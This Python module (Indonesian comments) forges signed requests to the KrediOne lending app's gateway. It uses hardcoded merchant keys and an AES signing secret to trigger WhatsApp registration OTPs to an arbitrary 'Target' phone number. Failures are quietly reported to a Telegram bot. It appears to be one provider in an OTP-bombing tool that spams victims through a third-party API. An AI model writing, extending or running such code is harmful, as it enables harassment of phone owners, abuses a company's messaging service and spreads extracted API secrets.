"""Provider KrediOne – kirim OTP via API bertanda-tangan MD5."""
from __future__ import annotations

import hashlib
import os
import time
import warnings
from typing import Any
from urllib.parse import urlencode

import requests
from requests.sessions import Session

warnings.filterwarnings(
    "ignore",
    message="Unable to find acceptable character detection dependency",
)

BASE = "https://m.kredione.id"
API_BASE = f"{BASE}/gateway"
LANDING_URL = (
    f"{BASE}/#/registerV2"
    "?campaign_name=GG_h5_Search_kredione_Industry_fire_creditall_auto_20260331"
)

USER_AGENT = (
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"
)

_HEADERS = {
    "Accept": "application/json, text/plain, */*",
    "Content-Type": "application/json;charset=UTF-8",
    "Origin": BASE,
    "Referer": f"{BASE}/",
    "User-Agent": USER_AGENT,
}

MERCHANT_NO = "6666XF20230306001"
MSG_ID = "666"
APP_ID = "10000000006666001"
GW_PUBLIC_KEY = (
    "YyQyCaWdilrUL3oFZ6oeS8ZvWxHuGkmFsTZvq3eKYLyMY3autqJK2ik7EzuMpaCRBJ5ojwB3Ffs9vSqhT67Kx"
    "G3KbAiQgf12qNZDGYfVaAEtscbJXCcGvSDIWsbuZkmyH5NzlcsZsOR90HvGPZCD9OFcIYbksqfoDcLISB8kFaONi7"
    "TwYpofSuJLYGaJvDROyeG74kvJCriGBICGZE3MDVWej7pXaUtSnofre6GFJhUD673thInTvDLFiw7yS1GF"
)
AES_KEY = "5KF4efouyBWmx643Hps1uw=="
CHANNEL = "com.id.kredi360"
APP_MERCHANT = "ZF_360_CREDIT"

#SEND_METHOD = "sms"
SEND_METHOD = "whatsapp"
CHECK_ENDPOINT = "/idn-app-server/api/v2/users/check/"
SEND_ENDPOINT = "/idn-app-server/api/v2/verification/send_code/"


def _send_telegram_error(error_msg: str, mobile: str) -> None:
    """Kirim detail error ke Telegram secara background (tidak masuk terminal)."""
    token = os.getenv("TG_BOT_TOKEN")
    chat_id = os.getenv("TG_CHAT_ID")
    
    # Jika env tidak diset, langsung return (gagal diam-diam agar terminal bersih)
    if not token or not chat_id:
        return

    text = (
        f"🚨 *KrediOne OTP Error*\n\n"
        f"👤 *Target*: `{mobile}`\n"
        f"⚠️ *Error*: `{error_msg}`"
    )
    
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "Markdown"}
    
    try:
        # Timeout pendek agar tidak memblokir proses utama jika Telegram lambat
        requests.post(url, json=payload, timeout=15)
    except Exception:
        pass  # Abaikan jika pengiriman ke Telegram gagal


def _signed_headers(path: str, method: str) -> dict[str, str]:
    timestamp = int(time.time() * 1000)
    fields: dict[str, Any] = {
        "api_gw_public_key": GW_PUBLIC_KEY,
        "app_id": APP_ID,
        "merchant_no": MERCHANT_NO,
        "method_name": path,
        "msg_id": MSG_ID,
        "request_method": method,
        "sign_timestamp": timestamp,
    }
    raw = ""
    for key in sorted(fields):
        if key == "sign_timestamp":
            raw += "timestamp" + str(fields[key])
        else:
            raw += key + str(fields[key])
    text = f"secret{AES_KEY}{raw}{AES_KEY}secret".upper()
    signature = hashlib.md5(text.encode()).hexdigest()
    return {
        "channel": CHANNEL,
        "appMerchant": APP_MERCHANT,
        "appId": "12",
        "Content-Type": "application/json;charset=UTF-8",
        "merchant_no": MERCHANT_NO,
        "msg_id": MSG_ID,
        "app_id": APP_ID,
        "method_name": path,
        "request_method": method,
        "sign_timestamp": str(timestamp),
        "api_gw_public_key": GW_PUBLIC_KEY,
        "request_sign": signature,
    }


class _KredioneAuth:

    def __init__(self, session: Session | None = None):
        self.s = session or self._new_session()

    @staticmethod
    def _new_session() -> Session:
        s = Session()
        s.headers.update(_HEADERS)
        s.get(LANDING_URL, timeout=30)
        return s

    def _request(self, method: str, path: str) -> dict:
        url = API_BASE + path
        res = self.s.request(
            method.upper(),
            url,
            headers=_signed_headers(path, method),
            timeout=30,
        )
        res.raise_for_status()
        body = res.json()
        if not isinstance(body, dict):
            raise RuntimeError(f"respons tidak valid: {body}")
        return body

    def send_otp(self, mobile: str, method: str = SEND_METHOD) -> dict:
        query = urlencode(
            {"method": method, "reason": "register", "phone_number": mobile}
        )
        return self._request("post", f"{SEND_ENDPOINT}?{query}")


def send_otp(mobile: str) -> bool:
    """Kirim OTP ke *mobile* via KrediOne. Kembalikan True jika berhasil."""
    try:
        auth = _KredioneAuth()
        res = auth.send_otp(mobile)

        # Jika sukses
        if res.get("suc") is True or res.get("status") == 0:
            return True
            
        # Jika server menolak
        error_msg = f"Server menolak: {res}"
        _send_telegram_error(error_msg, mobile)
        return False

    except Exception as exc:
        # Jika terjadi HTTPError (400 Bad Request), timeout, dsb.
        error_msg = f"{type(exc).__name__}: {exc}"
        _send_telegram_error(error_msg, mobile)
        return False